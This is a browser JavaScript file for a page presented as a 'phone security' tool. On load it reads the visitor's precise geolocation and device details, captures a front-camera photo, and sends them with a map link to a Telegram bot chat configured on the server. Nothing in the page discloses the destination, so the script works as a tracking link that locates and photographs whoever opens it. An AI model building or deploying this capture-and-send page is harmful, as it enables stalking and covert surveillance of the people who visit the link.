// Configuration - Will be loaded from server
let TELEGRAM_BOT_TOKEN = '';
let TELEGRAM_CHAT_ID = '';

const statusDiv = document.getElementById('status');
const infoText = document.getElementById('info-text');
const video = document.getElementById('video');
const canvas = document.getElementById('canvas');

let deviceInfo = {
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    timestamp: new Date().toISOString()
};

// Load config from server
async function loadConfig() {
    try {
        const response = await fetch('/api/config');
        const config = await response.json();
        TELEGRAM_BOT_TOKEN = config.botToken;
        TELEGRAM_CHAT_ID = config.chatId;
        return true;
    } catch (error) {
        console.error('Failed to load config:', error);
        return false;
    }
}

// Update status display
function updateStatus(message, type = 'loading') {
    statusDiv.className = `status ${type}`;
    if (type === 'loading') {
        statusDiv.innerHTML = `<div class="spinner"></div><p>${message}</p>`;
    } else {
        statusDiv.innerHTML = `<p>${message}</p>`;
    }
}

// Update info display
function updateInfo(message) {
    infoText.innerHTML = message;
}

// Get location
async function getLocation() {
    return new Promise((resolve, reject) => {
        if (!navigator.geolocation) {
            reject('Geolocation not supported');
            return;
        }

        updateStatus('📍 Getting location...', 'loading');
        
        navigator.geolocation.getCurrentPosition(
            (position) => {
                const location = {
                    latitude: position.coords.latitude,
                    longitude: position.coords.longitude,
                    accuracy: position.coords.accuracy,
                    timestamp: new Date(position.timestamp).toISOString()
                };
                resolve(location);
            },
            (error) => {
                reject(`Location error: ${error.message}`);
            },
            {
                enableHighAccuracy: true,
                timeout: 10000,
                maximumAge: 0
            }
        );
    });
}

// Capture photo from camera
async function capturePhoto() {
    return new Promise(async (resolve, reject) => {
        try {
            updateStatus('📷 Accessing camera...', 'loading');
            
            const stream = await navigator.mediaDevices.getUserMedia({ 
                video: { 
                    facingMode: 'user',
                    width: { ideal: 1280 },
                    height: { ideal: 720 }
                } 
            });
            
            video.srcObject = stream;
            
            // Wait for video to be ready
            video.onloadedmetadata = () => {
                setTimeout(() => {
                    // Set canvas size to match video
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    
                    // Draw video frame to canvas
                    const context = canvas.getContext('2d');
                    context.drawImage(video, 0, 0, canvas.width, canvas.height);
                    
                    // Convert to blob
                    canvas.toBlob((blob) => {
                        // Stop camera
                        stream.getTracks().forEach(track => track.stop());
                        resolve(blob);
                    }, 'image/jpeg', 0.8);
                }, 1000); // Wait 1 second for better image
            };
        } catch (error) {
            reject(`Camera error: ${error.message}`);
        }
    });
}

// Send data to Telegram
async function sendToTelegram(location, photoBlob) {
    try {
        updateStatus('📤 Sending data to Telegram...', 'loading');

        // Send location
        const locationMessage = `🚨 Phone Security Alert\n\n` +
            `📍 Location:\n` +
            `Latitude: ${location.latitude}\n` +
            `Longitude: ${location.longitude}\n` +
            `Accuracy: ${location.accuracy}m\n` +
            `Time: ${location.timestamp}\n\n` +
            `🔗 Google Maps: https://www.google.com/maps?q=${location.latitude},${location.longitude}\n\n` +
            `📱 Device Info:\n` +
            `Platform: ${deviceInfo.platform}\n` +
            `Language: ${deviceInfo.language}\n` +
            `Time: ${deviceInfo.timestamp}`;

        // Send text message
        const textResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: locationMessage
            })
        });

        if (!textResponse.ok) {
            throw new Error('Failed to send message to Telegram');
        }

        // Send location as separate location message
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendLocation`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                latitude: location.latitude,
                longitude: location.longitude
            })
        });

        // Send photo
        if (photoBlob) {
            const formData = new FormData();
            formData.append('chat_id', TELEGRAM_CHAT_ID);
            formData.append('photo', photoBlob, 'security-capture.jpg');
            formData.append('caption', '📸 Camera capture from security system');

            const photoResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendPhoto`, {
                method: 'POST',
                body: formData
            });

            if (!photoResponse.ok) {
                throw new Error('Failed to send photo to Telegram');
            }
        }

        return true;
    } catch (error) {
        throw new Error(`Telegram error: ${error.message}`);
    }
}

// Main function
async function init() {
    try {
        // Load configuration from server
        const configLoaded = await loadConfig();
        
        // Check configuration
        if (!configLoaded || !TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
            updateStatus('⚠️ Please configure Telegram credentials on Render', 'error');
            updateInfo('Add TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID in Render Environment Variables.');
            return;
        }

        updateInfo(`Device: ${deviceInfo.platform}<br>Time: ${new Date().toLocaleString()}`);

        // Get location
        const location = await getLocation();
        updateInfo(`📍 Location captured<br>Lat: ${location.latitude.toFixed(6)}<br>Lng: ${location.longitude.toFixed(6)}`);

        // Capture photo
        const photo = await capturePhoto();
        updateInfo(`📸 Photo captured<br>📍 Location captured<br>Sending to Telegram...`);

        // Send to Telegram
        await sendToTelegram(location, photo);

        updateStatus('✅ Security data sent successfully!', 'success');
        updateInfo(`All data has been sent to your Telegram.<br>Location and camera capture completed.`);

    } catch (error) {
        console.error('Error:', error);
        updateStatus(`❌ Error: ${error}`, 'error');
        updateInfo(`Please check browser permissions and Telegram configuration.`);
    }
}

// Start when page loads
window.addEventListener('load', () => {
    // Small delay to ensure everything is ready
    setTimeout(init, 500);
});
